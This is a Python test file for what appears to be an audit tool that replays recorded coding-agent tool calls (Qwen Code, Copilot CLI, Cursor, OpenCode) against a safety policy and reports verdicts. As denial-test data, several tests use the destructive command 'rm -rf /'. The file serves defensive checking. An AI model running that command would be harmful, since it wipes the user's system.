                    (main, "run_shell_command", {"command": "echo rec869", "description": "recording step"}),
                    (main, "run_shell_command", {"command": "echo resumed869", "description": "recording step"}),
                    (main, "write_file", {"file_path": notes, "content": "one\n"}),   # the memory extractor's
                    (main, "read_file", {"file_path": notes}),
                    (main, "edit", {"file_path": notes, "old_string": "one", "new_string": "uno"}),
                    (second, "run_shell_command", {"command": "echo resumed869", "description": "recording step"})]
        engine = load_policy(DEFAULT_POLICY)
        expected = []
        for session, name, args in recorded:
            tool, mapped = agent_hooks.tool("qwen", name, args)
            expected.append((session, tool, evaluate(engine, tool, mapped)[0]["verdict"]))
        self.assertEqual(sorted((c["session"], c["tool"], c["verdict"]) for c in report["calls"]), sorted(expected))
        self.assertEqual(sorted({c["tool"] for c in report["calls"]}), ["Bash", "Edit", "Read", "Write"])
        self.assertEqual((report["skipped_malformed"], report["unreadable"]), (0, []))
        self.assertEqual(report["agents"], {"qwen": {"folder": str(qwen / "projects"), "calls": 9, "sessions": 2}})

    def test_qwen_code_counts_a_telemetry_call_only_when_no_function_call_has_its_id(self):
        """#869: a call is logged twice, as a functionCall and in telemetry, and counts once; a call only telemetry
        holds (a background agent's) counts, with its own name and args."""
        _write_jsonl(self.root / "projects" / "p" / "chats" / "q1.jsonl", [
            _qwen_call("c1", "run_shell_command", {"command": "ls"}),
            _qwen_logged("c1", "run_shell_command", {"command": "ls"}),
            _qwen_logged("c2", "run_shell_command", {"command": "rm -rf /"}),
            _qwen_logged("c2", "run_shell_command", {"command": "rm -rf /"})])
        report = audit.audit(str(self.root / "projects"), agent="qwen")
        self.assertEqual(sorted((c["tool"], c["verdict"]) for c in report["calls"]),
                         [("Bash", "allow"), ("Bash", "deny")])

    def test_a_qwen_code_file_it_cant_read_is_unreadable_never_an_empty_session(self):
        """#869 review: a session file with no Qwen Code record in it (not JSON, an empty file, JSON of another shape)
        is reported unreadable, and no session or call is counted for it."""
        chats = self.root / "projects" / "p" / "chats"
        _write_jsonl(chats / "a.jsonl", ["not json", "{broken"])
        _write_jsonl(chats / "b.jsonl", [])
        _write_jsonl(chats / "c.jsonl", [{"role": "assistant", "content": [{"type": "tool_use", "name": "Bash"}]}])
        report = audit.audit(str(self.root / "projects"), agent="qwen")
        self.assertEqual(sorted(os.path.basename(u["path"]) for u in report["unreadable"]),
                         ["a.jsonl", "b.jsonl", "c.jsonl"])
        self.assertTrue(all("no Qwen Code session record" in u["error"] for u in report["unreadable"]))
        self.assertEqual((report["sessions"], report["calls"], report["skipped_malformed"]), (0, [], 0))

    def test_qwen_code_lines_of_the_wrong_shape_are_malformed_and_the_rest_is_read(self):
        """#869: in a session file, a line that isn't JSON, an assistant record whose message or parts aren't Qwen
        Code's, a functionCall that isn't an object and a tool_call telemetry record without its id, name or args are
        each one malformed entry; the session's calls are still read."""
        _write_jsonl(self.root / "projects" / "p" / "chats" / "q1.jsonl", [
            _qwen_rec("user"), "not json",
            _qwen_rec("assistant", message="x"), _qwen_rec("assistant", message={"parts": [1]}),
            _qwen_rec("assistant", message={"parts": [{"functionCall": "x"}]}),
            _qwen_logged(1, "run_shell_command", {"command": "ls"}),
            _qwen_call("c1", "run_shell_command", {"command": "rm -rf /"})])
        report = audit.audit(str(self.root / "projects"), agent="qwen")
        self.assertEqual(report["skipped_malformed"], 5)
        self.assertEqual([(c["session"], c["verdict"]) for c in report["calls"]], [("q1", "deny")])

    def test_qwen_code_since_goes_by_each_calls_record_time(self):
        _write_jsonl(self.root / "projects" / "p" / "chats" / "q1.jsonl", [
            _qwen_call("c1", "run_shell_command", {"command": "rm -rf /"}, days_ago=10),
            _qwen_call("c2", "run_shell_command", {"command": "ls"}, days_ago=1)])
        report = audit.audit(str(self.root / "projects"), agent="qwen", since="7d")
        self.assertEqual(report["counts"], {"allow": 1, "ask": 0, "deny": 0, "flag": 0})

    def test_qwen_code_call_counts_once_in_its_session_by_its_id(self):
        """A functionCall written again with its id (in the file, or in a copy of the session's file) counts once; a
        call with no id is a call of its own; a session's name is its sessionId."""
        call = _qwen_call("c1", "read_file", {"file_path": "a"})
        chats = self.root / "projects" / "p" / "chats"
        _write_jsonl(chats / "q1.jsonl", [call, call])
        _write_jsonl(chats / "q1-copy.jsonl", [call])
        noid = _qwen_call("x", "read_file", {"file_path": "b"}, session="q2")
        del noid["message"]["parts"][0]["functionCall"]["id"]
        _write_jsonl(chats / "q2.jsonl", [noid, noid])
        calls = audit.audit(str(self.root / "projects"), agent="qwen")["calls"]
        self.assertEqual(sorted(c["session"] for c in calls), ["q1", "q2", "q2"])

    def test_qwen_code_root_is_its_projects_folder_what_holds_it_a_project_or_its_chats_folder(self):
        """Each level of ROOT reads the same sessions, and a folder that is none of them is refused with the folder to
        give, not read as a clean zero; a project's other files aren't read."""
        qwen = self._qwen_sessions()
        project = qwen / "projects" / "-home-runner-work--temp-work869"
        _write_jsonl(project / "memory" / "x.jsonl", [_qwen_call("m1", "run_shell_command", {"command": "rm -rf /"})])
        for root in (qwen, qwen / "projects", project, project / "chats"):
            with self.subTest(root=str(root)):
                report = audit.audit(str(root), agent="qwen")
                self.assertEqual((len(report["calls"]), report["sessions"], report["unreadable"]), (9, 2, []))
        other = self.root / "other"
        _write_jsonl(other / "s.jsonl", [_qwen_call("c1", "read_file", {"file_path": "a"})])
        code, _, err = _run(str(other), "--agent", "qwen")
        self.assertEqual(code, 2)
        self.assertIn("~/.qwen/projects", err)

    def test_qwen_code_folder_is_qwen_runtime_dir_else_qwen_home_else_home(self):
        """Qwen Code 0.27.4 keeps its sessions in projects/ of $QWEN_RUNTIME_DIR, else of $QWEN_HOME (its own folder,
        not a home that holds .qwen), else of ~/.qwen; with no ROOT, audit reads that folder."""
        home = self.root / "home"
        with mock.patch.dict(os.environ, _home(home)):
            for k in ("QWEN_RUNTIME_DIR", "QWEN_HOME", "CLINE_DIR", "CLINE_DATA_DIR", "CLINE_SESSION_DATA_DIR",
                      "CLAUDE_CONFIG_DIR", "GEMINI_CLI_HOME", "CODEX_HOME"):
                os.environ.pop(k, None)
            self.assertEqual(audit.qwen_root(), str(home / ".qwen" / "projects"))
            os.environ["QWEN_HOME"] = str(self.root / "qh")
            self.assertEqual(audit.qwen_root(), str(self.root / "qh" / "projects"))
            os.environ["QWEN_RUNTIME_DIR"] = str(self.root / "rt")
            self.assertEqual(audit.qwen_root(), str(self.root / "rt" / "projects"))
            shutil.copytree(QWEN_RECORDED / "projects", self.root / "rt" / "projects")
            code, out, err = _run("--json")
        self.assertEqual(code, 0, err)
        self.assertEqual(json.loads(out)["agents"],
                         {"qwen": {"folder": str(self.root / "rt" / "projects"), "calls": 9, "sessions": 2}})

    def _copilot_sessions(self) -> Path:
        """The Copilot CLI session in tests/data/audit/copilot-cli, copied to <root>/.copilot."""
        dst = self.root / ".copilot"
        shutil.copytree(COPILOT_SESSIONS / "session-state", dst / "session-state")
        return dst

    def test_copilot_cli_session_is_read_as_its_hook_maps_it(self):
        """#1331: every tool.execution_start of the session, mapped as Copilot CLI's hook maps it (bash as Bash, view
        as Read), the call the person turned down too, which the default policy denies."""
        copilot = self._copilot_sessions()
        code, out, err = _run(str(copilot / "session-state"), "--agent", "copilot", "--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        self.assertEqual([(c["tool"], c["verdict"]) for c in report["calls"]],
                         [("Bash", "allow"), ("Read", "allow"), ("Edit", "allow"), ("Bash", "deny")])
        self.assertEqual({c["session"] for c in report["calls"]}, {"5f0c2a8e-3b1d-4e7a-9c61-2d8f4b7a1e90"})
        self.assertEqual((report["skipped_malformed"], report["unreadable"]), (0, []))
        self.assertEqual(report["agents"], {"copilot": {"folder": str(copilot / "session-state"), "calls": 4,
                                                        "sessions": 1}})

    def test_copilot_cli_call_counts_once_in_its_session_by_its_id(self):
        """An event written twice (a resumed session) and a sub-agent's call copied into the session (agentId,
        occurredAt) count once; the same id in another session counts there; a call with no id counts each time."""
        state = self.root / "session-state"
        call = _copilot_call("c1", "bash", {"command": "ls"})
        _write_jsonl(state / "s1" / "events.jsonl", [
            call, call, {**call, "agentId": "a1", "occurredAt": call["timestamp"]}])
        noid = _copilot_call("x", "view", {"path": "a"})
        del noid["data"]["toolCallId"]
        _write_jsonl(state / "s2" / "events.jsonl", [call, noid, noid])
        calls = audit.audit(str(state), agent="copilot")["calls"]
        self.assertEqual(sorted((c["session"], c["tool"]) for c in calls),
                         [("s1", "Bash"), ("s2", "Bash"), ("s2", "Read"), ("s2", "Read")])

    def test_copilot_cli_lines_of_the_wrong_shape_are_malformed_and_the_rest_is_read(self):
        """A line that isn't JSON, and a tool.execution_start whose data, toolName or arguments aren't Copilot CLI's,
        are each one malformed entry; a call with no arguments is read; other events aren't calls."""
        good = _copilot_call("c1", "bash", {"command": "rm -rf /"})
        noargs = _copilot_call("c2", "list_powershell", {})
        del noargs["data"]["arguments"]
        _write_jsonl(self.root / "session-state" / "s1" / "events.jsonl", [
            {"type": "session.start", "data": {"sessionId": "s1"}}, "not json",
            {"type": "tool.execution_start", "data": "x"}, _copilot_call("c3", 7, {}),
            _copilot_call("c4", "bash", "ls"), noargs, good,
            {"type": "tool.execution_complete", "data": {"toolCallId": "c1", "success": False}}])
        report = audit.audit(str(self.root / "session-state"), agent="copilot")
        self.assertEqual(report["skipped_malformed"], 4)
        self.assertEqual([(c["tool"], c["verdict"]) for c in report["calls"]][-1], ("Bash", "deny"))
        self.assertEqual(len(report["calls"]), 2)

    def test_a_copilot_cli_event_log_it_cant_read_is_unreadable_never_an_empty_session(self):
        """#1372 review: an events.jsonl with neither a session.start nor a tool.execution_start event in it (events
        named as a later Copilot CLI might name them, an empty file, lines that aren't JSON) is reported unreadable,
        and no session, call or malformed line is counted for it."""
        state = self.root / "session-state"
        _write_jsonl(state / "a" / "events.jsonl", [
            {"type": "session.begin", "data": {"sessionId": "a"}},
            {"type": "tool.call_started", "data": {"toolCallId": "c1", "toolName": "bash", "arguments": {}}}])
        _write_jsonl(state / "b" / "events.jsonl", [])
        _write_jsonl(state / "c" / "events.jsonl", ["not json", "{broken"])
        report = audit.audit(str(state), agent="copilot")
        self.assertEqual(sorted(Path(u["path"]).parent.name for u in report["unreadable"]), ["a", "b", "c"])
        self.assertTrue(all(u["error"] == "no Copilot CLI session event in it" for u in report["unreadable"]))
        self.assertEqual((report["sessions"], report["calls"], report["skipped_malformed"]), (0, [], 0))

    def test_a_copilot_cli_session_with_no_tool_calls_reads_as_zero_calls(self):
        """A session with a session.start and no tool call (a chat that used no tools) is read, not unreadable."""
        _write_jsonl(self.root / "session-state" / "s1" / "events.jsonl", [
            {"type": "session.start", "data": {"sessionId": "s1"}},
            {"type": "user.message", "data": {"content": "hi"}},
            {"type": "assistant.message", "data": {"content": "hello"}}])
        report = audit.audit(str(self.root / "session-state"), agent="copilot")
        self.assertEqual((report["calls"], report["unreadable"], report["skipped_malformed"]), ([], [], 0))

    def test_copilot_cli_since_goes_by_each_calls_time_its_occurred_at_first(self):
        _write_jsonl(self.root / "session-state" / "s1" / "events.jsonl", [
            _copilot_call("c1", "bash", {"command": "rm -rf /"}, days_ago=10),
            _copilot_call("c2", "bash", {"command": "rm -rf /"},   # a copy recorded today of a call made 10 days ago
                          occurredAt=(datetime.now(timezone.utc) - timedelta(days=10)).isoformat()),
            _copilot_call("c3", "bash", {"command": "ls"}, days_ago=1)])
        report = audit.audit(str(self.root / "session-state"), agent="copilot", since="7d")
        self.assertEqual(report["counts"], {"allow": 1, "ask": 0, "deny": 0, "flag": 0})

    def test_copilot_cli_root_is_its_session_state_folder_what_holds_it_or_one_session(self):
        """Each level of ROOT reads the same session, and a folder that is none of them is refused with the folder to
        give, not read as a clean zero; a session's other files aren't read."""
        copilot = self._copilot_sessions()
        session = copilot / "session-state" / "5f0c2a8e-3b1d-4e7a-9c61-2d8f4b7a1e90"
        _write_jsonl(session / "files" / "x.jsonl", [_copilot_call("f1", "bash", {"command": "rm -rf /"})])
        for root in (copilot, copilot / "session-state", session):
            with self.subTest(root=str(root)):
                report = audit.audit(str(root), agent="copilot")
                self.assertEqual((len(report["calls"]), report["sessions"], report["unreadable"]), (4, 1, []))
        other = self.root / "other"
        _write_jsonl(other / "s.jsonl", [_copilot_call("c1", "bash", {"command": "ls"})])
        code, _, err = _run(str(other), "--agent", "copilot")
        self.assertEqual(code, 2)
        self.assertIn("~/.copilot/session-state", err)

    def test_copilot_cli_folder_is_copilot_home_else_home(self):
        """Copilot CLI keeps its sessions in session-state/ of $COPILOT_HOME, else of ~/.copilot; with no ROOT, audit
        reads that folder."""
        home = self.root / "home"
        with mock.patch.dict(os.environ, _home(home)):
            self.assertEqual(audit.copilot_root(), str(home / ".copilot" / "session-state"))
            os.environ["COPILOT_HOME"] = str(self.root / "ch")
            self.assertEqual(audit.copilot_root(), str(self.root / "ch" / "session-state"))
            shutil.copytree(COPILOT_SESSIONS / "session-state", self.root / "ch" / "session-state")
            code, out, err = _run("--json")
        self.assertEqual(code, 0, err)
        self.assertEqual(json.loads(out)["agents"],
                         {"copilot": {"folder": str(self.root / "ch" / "session-state"), "calls": 4, "sessions": 1}})

    def test_share_over_a_calls_file(self):
        _write_jsonl(self.root / "calls.jsonl", [_line("Bash", {"command": "rm -rf /"}, session="s1")])
        page = audit.share(audit.audit(calls=str(self.root / "calls.jsonl")))
        self.assertEqual(page.splitlines()[:3], [
            f"Tracekit {__version__} field report (tracekit audit --share): the whole calls file",
            "a replay against today's policy, not a signed record: 1 coding-agent session",
            "Tool calls: 1   allow 0, flag 0, ask 0, deny 1"])
        self.assertNotIn("s1", page)

    def test_cursor_shell_is_decided_as_bash(self):
        """#716: a Cursor tool's name is mapped as its hook maps it."""
        args = {"command": "rm -rf /", "description": "clean"}
        _write_jsonl(self.root / "C-src-app" / "agent-transcripts" / "c1" / "c1.jsonl", [
            {"role": "user", "message": {"content": [{"type": "tool_use", "name": "Shell", "input": args}]}},
            _cursor_call("Shell", args)])
        tool, mapped = agent_hooks.tool("cursor", "Shell", args)
        expected = evaluate(load_policy(DEFAULT_POLICY), tool, mapped)[0]
        report = audit.audit(str(self.root), agent="cursor")
        self.assertEqual(len(report["calls"]), 1)
        call = report["calls"][0]
        self.assertEqual((call["agent"], call["session"], call["tool"], call["time"], call["verdict"], call["rule_ids"]),
                         ("cursor", "c1", "Bash", None, expected["verdict"], expected["rule_ids"]))
        self.assertEqual(call["verdict"], "deny")

    def test_cursor_subagent_and_flat_files_count_under_their_session(self):
        transcripts = self.root / "C-src-app" / "agent-transcripts"
        ls = _cursor_call("Shell", {"command": "ls"})
        _write_jsonl(transcripts / "c1" / "c1.jsonl", [ls])
        _write_jsonl(transcripts / "c1" / "subagents" / "s9.jsonl", [ls, ls])   # no ids: a copy counts too
        _write_jsonl(transcripts / "old.jsonl", [ls])   # an older build's flat file
        _write_jsonl(self.root / "C-src-app" / "canvases" / "x.jsonl", [ls])   # not a transcript
        report = audit.audit(str(self.root), agent="cursor")
        self.assertEqual(sorted(c["session"] for c in report["calls"]), ["c1", "c1", "c1", "old"])
        self.assertEqual(report["agents"]["cursor"]["sessions"], 2)

    def test_cursor_file_written_before_since_is_skipped(self):
        transcripts = self.root / "C-src-app" / "agent-transcripts"
        _write_jsonl(transcripts / "old" / "old.jsonl", [_cursor_call("Shell", {"command": "ls"})])
        eight_days_ago = (datetime.now(timezone.utc) - timedelta(days=8)).timestamp()
        os.utime(transcripts / "old" / "old.jsonl", (eight_days_ago, eight_days_ago))
        _write_jsonl(transcripts / "new" / "new.jsonl", [_cursor_call("Shell", {"command": "ls"})] * 2)
        report = audit.audit(str(self.root), since="7d", agent="cursor")
        self.assertEqual([c["session"] for c in report["calls"]], ["new", "new"])   # a file in the window counts whole

    def test_cursor_malformed_line_is_counted(self):
        _write_jsonl(self.root / "C-src-app" / "agent-transcripts" / "c1" / "c1.jsonl", [
            "{not json", _cursor_call("Shell", {"command": "ls"})])
        code, out, err = _run(str(self.root), "--agent", "cursor", "--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        self.assertEqual((report["skipped_malformed"], report["counts"]["allow"]), (1, 1))

    def test_cursor_root_can_be_a_project_or_its_transcripts_folder(self):
        """#755 review: a project's folder, or its agent-transcripts folder, reads what the projects folder reads."""
        project = self.root / "C-src-app"
        _write_jsonl(project / "agent-transcripts" / "c1" / "c1.jsonl", [_cursor_call("Shell", {"command": "ls"})])
        _write_jsonl(project / "agent-transcripts" / "old.jsonl", [_cursor_call("Shell", {"command": "ls"})])
        for root in (self.root, project, project / "agent-transcripts"):
            with self.subTest(root=root.name):
                report = audit.audit(str(root), agent="cursor")
                self.assertEqual(sorted(c["session"] for c in report["calls"]), ["c1", "old"])

    def test_with_no_root_cursors_folder_is_read(self):
        home = self.root / "home"
        folder = home / ".cursor" / "projects"
        _write_jsonl(folder / "p" / "agent-transcripts" / "c1" / "c1.jsonl",
                     [_cursor_call("Shell", {"command": "rm -rf /"})])
        with mock.patch.dict(os.environ, {"HOME": str(home), "USERPROFILE": str(home)}):
            os.environ.pop("CLAUDE_CONFIG_DIR", None)
            code, out, _ = _run("--json")
        self.assertEqual(code, 0)
        report = json.loads(out)
        self.assertEqual(report["agents"], {"cursor": {"folder": str(folder), "calls": 1, "sessions": 1}})
        call = report["calls"][0]
        self.assertEqual((call["agent"], call["session"], call["tool"], call["verdict"]),
                         ("cursor", "c1", "Bash", "deny"))


    def _opencode_db(self, folder: Path | None = None, name: str = "opencode.db", extra=()) -> Path:
        """A database with the columns of OpenCode's session and part tables the reader uses, holding the recorded session's rows
        (tests/data/audit/opencode-1.19.5), plus `extra` parts (id, session, time, data)."""
        rows = json.loads(OPENCODE_RECORDED.read_text())
        folder = folder or self.root / "oc"
        folder.mkdir(parents=True, exist_ok=True)
        con = sqlite3.connect(folder / name)
        con.execute("CREATE TABLE session (id text PRIMARY KEY, parent_id text, directory text NOT NULL, path text, "
                    "version text NOT NULL, agent text, time_created integer NOT NULL, time_updated integer NOT NULL)")
        con.execute("CREATE TABLE session_message (id text PRIMARY KEY, session_id text NOT NULL, "   # 1.19.5 has it too
                    "time_created integer NOT NULL, data text)")
        con.execute("CREATE TABLE part (id text PRIMARY KEY, message_id text NOT NULL, session_id text NOT NULL, "
                    "time_created integer NOT NULL, time_updated integer NOT NULL, data text NOT NULL)")
        for r in rows["session"]:
            con.execute("INSERT INTO session VALUES (:id, :parent_id, :directory, :path, :version, :agent, "
                        ":time_created, :time_updated)", r)
        for r in rows["part"]:
            con.execute("INSERT INTO part VALUES (:id, :message_id, :session_id, :time_created, :time_updated, :data)", r)
        for pid, session, at, data in extra:
            con.execute("INSERT INTO part VALUES (?, 'msg', ?, ?, ?, ?)", (pid, session, at, at, data))
        con.commit()
        con.close()
        return folder / name

    @staticmethod
    def _oc_part(tool, args, call="c", status="completed", start=None):
        state = {"status": status, "input": args}
        if start is not None:
            state["time"] = {"start": start, "end": start + 1}
        return json.dumps({"type": "tool", "tool": tool, "callID": call, "state": state}, separators=(",", ":"))

    def test_opencode_recorded_session_is_read_as_its_hook_maps_it(self):
        """#885: the five calls of the recorded OpenCode 1.19.5 session, each mapped as its hook maps it."""
        db = self._opencode_db()
        sid = json.loads(OPENCODE_RECORDED.read_text())["session"][0]["id"]
        folder = "C:\\Users\\user\\Desktop\\oc-test"
        hello = folder + "\\hello.txt"
        recorded = [("bash", {"command": f'Get-ChildItem -LiteralPath "{folder}" -Force | Select-Object Name, Mode, Length',
                              "workdir": folder}),
                    ("write", {"content": "hi", "filePath": hello}), ("read", {"filePath": hello}),
                    ("edit", {"filePath": hello, "oldString": "hi", "newString": "hi\nsecond line"}),
                    ("read", {"filePath": hello})]
        engine = load_policy(DEFAULT_POLICY)
        expected = []
        for name, args in recorded:
            tool, mapped = agent_hooks.tool("opencode", name, args)
            expected.append((sid, tool, evaluate(engine, tool, mapped)[0]["verdict"]))
        code, out, err = _run(str(db.parent), "--agent", "opencode", "--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        self.assertEqual([(c["session"], c["tool"], c["verdict"]) for c in report["calls"]], expected)
        self.assertEqual(sorted({c["tool"] for c in report["calls"]}), ["Bash", "Edit", "Read", "Write"])
        self.assertEqual((report["skipped_malformed"], report["unreadable"]), (0, []))
        self.assertEqual(report["agents"], {"opencode": {"folder": str(db.parent), "calls": 5, "sessions": 1}})

    def test_opencode_shell_call_the_default_policy_denies_is_denied(self):
        sid = json.loads(OPENCODE_RECORDED.read_text())["session"][0]["id"]
        db = self._opencode_db(extra=[("prt_z", sid, 1794965800000, self._oc_part("bash", {"command": "rm -rf /"}, "z"))])
        report = audit.audit(str(db.parent), agent="opencode")
        bad = [c for c in report["calls"] if c["verdict"] == "deny"]
        self.assertEqual([(c["tool"], c["agent"]) for c in bad], [("Bash", "opencode")])

    def test_opencode_repeated_call_counts_once_but_the_same_call_later_with_another_id_twice(self):
        sid = json.loads(OPENCODE_RECORDED.read_text())["session"][0]["id"]
        run = self._oc_part("bash", {"command": "echo 1"}, "k", start=1794965800000)
        db = self._opencode_db(extra=[("prt_a", sid, 1794965800000, run), ("prt_b", sid, 1794965800001, run),
                                      ("prt_c", sid, 1794965800002, self._oc_part("bash", {"command": "echo 1"}, "k2"))])
        report = audit.audit(str(db.parent), agent="opencode")
        self.assertEqual(sum(1 for c in report["calls"] if c["tool"] == "Bash"), 3)   # 1 recorded + k once + k2

    def test_opencode_pending_part_is_no_call_and_a_malformed_one_is_counted(self):
        sid = json.loads(OPENCODE_RECORDED.read_text())["session"][0]["id"]
        bad = ['{"type":"tool"', '{"type":"tool","tool":5,"state":{"input":{}}}', '{"type":"tool","tool":"bash"}',
               '{"type":"tool","tool":"bash","state":{"input":[]}}', '[{"type":"tool"}]']
        extra = [(f"prt_m{i}", sid, 1794965800000 + i, d) for i, d in enumerate(bad)]
        extra.append(("prt_p", sid, 1794965800100, self._oc_part("bash", {}, "p", status="pending")))
        db = self._opencode_db(extra=extra)
        report = audit.audit(str(db.parent), agent="opencode")
        self.assertEqual((len(report["calls"]), report["skipped_malformed"]), (5, 5))

    def test_opencode_time_is_the_calls_start_else_the_parts_and_since_goes_by_it(self):
        sid = json.loads(OPENCODE_RECORDED.read_text())["session"][0]["id"]
        old = int((datetime.now(timezone.utc) - timedelta(days=10)).timestamp() * 1000)
        new = int((datetime.now(timezone.utc) - timedelta(days=1)).timestamp() * 1000)
        db = self._opencode_db(extra=[
            ("prt_1", sid, new, self._oc_part("bash", {"command": "echo a"}, "a", start=old)),   # started 10 days ago
            ("prt_2", sid, old, self._oc_part("bash", {"command": "echo b"}, "b")),   # no time of its own: the part's
            ("prt_3", sid, old, self._oc_part("bash", {"command": "echo c"}, "c", start=new))])
        report = audit.audit(str(db.parent), agent="opencode", since="3d", show=True)
        echoes = [c["text"] for c in report["calls"] if "echo" in c["text"]]
        self.assertEqual(len(echoes), 1)   # a started 10 days ago, b's part is 10 days old
        self.assertIn("echo c", echoes[0])

    def test_opencode_subagent_session_counts_under_its_root_session(self):
        sid = json.loads(OPENCODE_RECORDED.read_text())["session"][0]["id"]
        db = self._opencode_db(extra=[("prt_s", "ses_child", 1794965800000, self._oc_part("bash", {"command": "ls"}, "s"))])
        con = sqlite3.connect(db)
        con.execute("INSERT INTO session VALUES ('ses_child', ?, 'd', 'd', '1', 'general', 1, 1)", (sid,))
        con.commit()
        con.close()
        report = audit.audit(str(db.parent), agent="opencode")
        self.assertEqual({c["session"] for c in report["calls"]}, {sid})

    def test_opencode_root_that_isnt_its_data_folder_is_refused_never_read_as_a_clean_zero(self):
        self._opencode_db()
        for root, text in ((self.root, "is not OpenCode's data folder"), (self.root / "no-such", "no such folder")):
            code, _, err = _run(str(root), "--agent", "opencode")
            self.assertEqual(code, 2)
            self.assertIn(text, err)
        junk = self.root / "junk"
        junk.mkdir()
        (junk / "opencode.db").write_bytes(b"not a database" * 100)
        code, _, err = _run(str(junk), "--agent", "opencode")
        self.assertEqual(code, 2)
        self.assertIn("is not an OpenCode database", err)
        other = self.root / "two"
        for name in ("opencode-dev.db", "opencode-beta.db"):
            self._opencode_db(other, name)
        code, _, err = _run(str(other), "--agent", "opencode")
        self.assertEqual(code, 2)
        self.assertIn("2 OpenCode databases", err)
        only = self._opencode_db(self.root / "one", "opencode-dev.db")
        code, out, err = _run(str(only.parent), "--agent", "opencode", "--json")
        self.assertEqual((code, json.loads(out)["agents"]["opencode"]["calls"]), (0, 5), err)

    def test_opencode_folder_is_xdg_data_home_else_local_share_in_home(self):
        home = self.root / "home"
        with mock.patch.dict(os.environ, _home(home)):
            os.environ.pop("XDG_DATA_HOME", None)
            self.assertEqual(audit.opencode_root(), os.path.join(str(home), ".local", "share", "opencode"))
            self._opencode_db(home / ".local" / "share" / "opencode")
            code, out, err = _run("--json")   # no ROOT: every reader's default folder that exists
            self.assertEqual(code, 0, err)
            self.assertEqual(json.loads(out)["agents"]["opencode"]["calls"], 5)
            with mock.patch.dict(os.environ, {"XDG_DATA_HOME": str(self.root / "xdg")}):
                self.assertEqual(audit.opencode_root(), str(self.root / "xdg" / "opencode"))


    def test_opencode_2x_database_is_refused_plainly_even_when_it_still_holds_1x_calls(self):
        db = self._opencode_db()   # with session_message, which 1.19.5 has: a 1.x database reads its 5 calls
        code, out, err = _run(str(db.parent), "--agent", "opencode", "--json")
        self.assertEqual((code, json.loads(out)["agents"]["opencode"]["calls"]), (0, 5), err)
        con = sqlite3.connect(db)
        con.execute("CREATE TABLE session_v2 (id text PRIMARY KEY)")   # 2.0 to 2.2: no session_part yet
        con.commit()
        code, _, err = _run(str(db.parent), "--agent", "opencode")
        self.assertEqual(code, 2)
        self.assertIn("OpenCode 2.x's database, which isn't read yet", err)
        self.assertIn("--calls FILE --agent opencode", err)
        con.execute("DROP TABLE session_v2")
        con.execute("CREATE TABLE session_part (id text PRIMARY KEY)")   # session_part alone is 2.x as well
        con.commit()
        code, _, err = _run(str(db.parent), "--agent", "opencode")
        self.assertEqual(code, 2)
        self.assertIn("OpenCode 2.x's database, which isn't read yet", err)
        con.close()

    def test_opencode_forked_session_counts_its_copied_calls_once_and_calls_without_an_id_each_time(self):
        sid = json.loads(OPENCODE_RECORDED.read_text())["session"][0]["id"]
        a = self._oc_part("bash", {"command": "echo a"}, "k", start=1794965800000)
        b = self._oc_part("bash", {"command": "echo b"}, "k2", start=1794965800000)   # same id, another start: a call
        b2 = self._oc_part("bash", {"command": "echo b"}, "k2", start=1794965900000)
        none = json.dumps({"type": "tool", "tool": "bash", "state": {"status": "completed", "input": {"command": "echo n"}}},
                          separators=(",", ":"))   # as OpenCode writes its JSON
        other = json.dumps({"type": "tool", "tool": "bash", "callID": 7, "state": {"input": {"command": "echo i"}}},
                           separators=(",", ":"))
        db = self._opencode_db(extra=[("prt_a", sid, 1, a), ("prt_b", sid, 2, b), ("prt_b2", sid, 3, b2),
                                      ("prt_n1", sid, 4, none), ("prt_n2", sid, 5, none),
                                      ("prt_i1", sid, 6, other), ("prt_i2", sid, 7, other),
                                      ("prt_a_fork", "ses_fork", 8, a), ("prt_b_fork", "ses_fork", 9, b)])
        con = sqlite3.connect(db)   # a fork: its own session, no parent_id, every part copied
        con.execute("INSERT INTO session VALUES ('ses_fork', NULL, 'd', 'd', '1', 'build', 1, 1)")
        con.commit()
        con.close()
        report = audit.audit(str(db.parent), agent="opencode", show=True)
        texts = sorted(c["text"] for c in report["calls"] if "echo" in c["text"])
        self.assertEqual(len(texts), 7)   # a once, b and b2, n twice, i twice
        self.assertEqual(sum("echo b" in t for t in texts), 2)
        self.assertEqual(sum("echo a" in t for t in texts), 1)
        self.assertEqual(sum("echo n" in t for t in texts), 2)
        self.assertEqual(sum("echo i" in t for t in texts), 2)
        self.assertEqual({c["session"] for c in report["calls"]}, {sid})   # a, b in the first session that holds them

    def test_opencode_folder_without_a_database_is_unreadable_by_default_and_an_error_as_a_root(self):
        home = self.root / "home"
        (home / ".local" / "share" / "opencode" / "log").mkdir(parents=True)   # OpenCode's, before its first session
        _write_jsonl(home / ".claude" / "projects" / "p" / "s1.jsonl",
                     [{"type": "assistant", "timestamp": "2026-11-10T14:02:11Z", "message": {"content": [
                         {"type": "tool_use", "id": "t1", "name": "Bash", "input": {"command": "ls"}}]}}])
        with mock.patch.dict(os.environ, _home(home)):
            os.environ.pop("XDG_DATA_HOME", None)
            os.environ.pop("CLAUDE_CONFIG_DIR", None)
            code, out, err = _run("--json")
            self.assertEqual(code, 0, err)
            report = json.loads(out)
            self.assertEqual(report["agents"]["claude"]["calls"], 1)
            self.assertEqual([u["path"] for u in report["unreadable"]], [str(home / ".local" / "share" / "opencode")])
            self.assertIn("is not OpenCode's data folder", report["unreadable"][0]["error"])
            code, _, err = _run(str(home / ".local" / "share" / "opencode"), "--agent", "opencode")
            self.assertEqual(code, 2)

    @unittest.skipIf(os.name == "nt", "a ? can't be in a Windows folder name")
    def test_opencode_database_is_opened_read_only_in_a_folder_named_with_hash_question_mark_and_percent(self):
        folder = self.root / "a#b?c%20d"
        db = self._opencode_db(folder)
        before = sorted(os.listdir(self.root))
        real = sqlite3.connect
        uris = []

        def spy(target, **kw):
            uris.append(target)
            return real(target, **kw)
        with mock.patch.object(audit.sqlite3, "connect", spy):
            code, out, err = _run(str(folder), "--agent", "opencode", "--json")
        self.assertEqual((code, json.loads(out)["agents"]["opencode"]["calls"]), (0, 5), err)
        self.assertEqual(sorted(os.listdir(self.root)), before)   # nothing created beside the folder
        self.assertEqual(os.listdir(folder), [db.name])
        self.assertTrue(uris[0].startswith("file:") and uris[0].endswith("?mode=ro") and "#" not in uris[0])
        con = real(uris[0], uri=True)
        self.addCleanup(con.close)
        with self.assertRaisesRegex(sqlite3.OperationalError, "readonly"):
            con.execute("DELETE FROM part")

